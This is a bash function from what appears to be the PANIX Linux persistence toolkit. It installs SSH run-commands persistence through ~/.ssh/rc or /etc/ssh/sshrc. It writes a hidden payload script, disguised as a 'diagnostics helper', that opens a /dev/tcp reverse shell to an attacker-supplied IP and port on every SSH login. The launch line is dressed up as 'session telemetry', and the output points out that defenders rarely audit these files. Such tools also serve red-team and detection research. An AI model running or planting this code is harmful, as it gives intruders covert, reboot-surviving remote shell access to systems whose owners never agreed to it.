setup_sshrc() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# SSH session run commands (sshrc) persistence.
	#
	# Abuses ~/.ssh/rc or /etc/ssh/sshrc to execute a payload on every
	# interactive SSH login to this host. Works at root (system-wide) or
	# user level (current user only).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_sshrc() {
		echo "Usage: ./panix.sh --sshrc [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (root — system-wide, fires for ALL SSH logins):"
				echo "sudo ./panix.sh --sshrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (user — current user only):"
				echo "./panix.sh --sshrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "./panix.sh --sshrc --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_sshrc
				exit 0
				;;
			* )
				echo "Invalid option for --sshrc: $1"
				echo "Try './panix.sh --sshrc --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --sshrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --sshrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --sshrc --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --sshrc --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local panix_dir=""
	local payload_script=""
	local sshrc_target=""

	if check_root; then
		is_root=1
		panix_dir="/usr/local/lib/.panix"
		payload_script="${panix_dir}/.sshrc-payload"
		sshrc_target="/etc/ssh/sshrc"
	else
		local current_user
		current_user=$(whoami)
		local user_home
		user_home=$(eval echo "~${current_user}")
		panix_dir="${user_home}/.local/lib/.panix"
		payload_script="${panix_dir}/.sshrc-payload"
		sshrc_target="${user_home}/.ssh/rc"
	fi

	mkdir -p "$panix_dir"

	echo "[*] Deployment scope: $([ $is_root -eq 1 ] && echo 'system-wide (root)' || echo "user-level ($(whoami))")"
	echo "[*] Target: $sshrc_target"

	# ================================================================
	# Step 1: Create payload script
	# ================================================================

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SSH session diagnostics helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_sr_lf="/tmp/.sshrc-probe-\$(id -u).lock"
_sr_cd=30
if [ -f "\$_sr_lf" ]; then
    _sr_lt=\$(stat -c %Y "\$_sr_lf" 2>/dev/null || echo 0)
    _sr_now=\$(date +%s)
    if [ \$((_sr_now - _sr_lt)) -lt \$_sr_cd ]; then
        exit 0
    fi
fi
touch "\$_sr_lf" 2>/dev/null

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SSH session diagnostics helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_sr_lf="/tmp/.sshrc-probe-\$(id -u).lock"
_sr_cd=30
if [ -f "\$_sr_lf" ]; then
    _sr_lt=\$(stat -c %Y "\$_sr_lf" 2>/dev/null || echo 0)
    _sr_now=\$(date +%s)
    if [ \$((_sr_now - _sr_lt)) -lt \$_sr_cd ]; then
        exit 0
    fi
fi
touch "\$_sr_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create/inject sshrc file
	# ================================================================
	#
	# IMPORTANT: When ~/.ssh/rc or /etc/ssh/sshrc exists, sshd does NOT
	# run its default xauth handling. If X11 forwarding is in use, we
	# must replicate the xauth cookie processing ourselves. The standard
	# approach is documented in sshd(8).
	#
	# The sshrc script receives the X11 auth protocol and cookie on stdin
	# if X11 forwarding is active.

	local sshrc_content="#!/bin/sh
# PANIX_SSHRC_START
# SSH session initialization — X11 auth forwarding and diagnostics

# Preserve X11 forwarding (sshd skips default xauth when rc exists)
if read proto cookie && [ -n \"\$DISPLAY\" ]; then
    if [ \"\$(echo \$DISPLAY | cut -c1-10)\" = \"localhost:\" ]; then
        echo add unix:\"\$(echo \$DISPLAY | cut -c11-)\" \$proto \$cookie
    else
        echo add \$DISPLAY \$proto \$cookie
    fi | xauth -q 2>/dev/null
fi

# Session telemetry collection
(nohup setsid ${payload_script} </dev/null >/dev/null 2>&1 &) 2>/dev/null
# PANIX_SSHRC_END"

	if [[ $is_root -eq 0 ]]; then
		# Create ~/.ssh/ if needed
		local ssh_dir
		ssh_dir=$(dirname "$sshrc_target")
		if [[ ! -d "$ssh_dir" ]]; then
			mkdir -p "$ssh_dir"
			chmod 0700 "$ssh_dir"
			echo "[*] Created $ssh_dir/"
		fi
	fi

	if [[ -f "$sshrc_target" ]]; then
		if grep -q "PANIX_SSHRC_START" "$sshrc_target" 2>/dev/null; then
			echo "[!] Already injected into $sshrc_target — skipping."
		else
			# Backup existing file
			cp -p "$sshrc_target" "${sshrc_target}.panix.bak"
			echo "[*] Backed up $sshrc_target → ${sshrc_target}.panix.bak"

			# The existing sshrc may already handle xauth. We prepend our block
			# which handles xauth + payload, then keep the rest of the file.
			# Since our block consumes the stdin (proto/cookie), we need to
			# replace the entire file to avoid double xauth processing.
			echo "$sshrc_content" > "$sshrc_target"
			echo "[+] Replaced $sshrc_target with PANIX version (original backed up)."
		fi
	else
		echo "$sshrc_content" > "$sshrc_target"
		echo "[+] Created $sshrc_target"
	fi

	chmod 0755 "$sshrc_target"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SSH session run commands (sshrc) persistence established!"
	echo "[*] sshrc file: $sshrc_target"
	echo "[*] Payload script: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY interactive SSH login to this host."
	echo ""
	echo "[*] This is SERVER-SIDE, INBOUND persistence:"
	echo "    Fires when someone SSHs INTO this machine."
	echo "    Different from --ssh-config (fires on OUTBOUND SSH)."
	echo "    Different from --sshd-opts (fires on pubkey auth probe)."
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots: yes (sshrc file persists)."
	echo "[*] X11 forwarding: preserved (xauth passthrough included)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check .bashrc, .profile, authorized_keys, sshd_config"
	echo "    - ~/.ssh/rc and /etc/ssh/sshrc are almost never audited"
	echo "    - The file is a standard OpenSSH feature, not an exploit"
	echo ""
	echo "[*] To test: ssh into this machine from another host."
}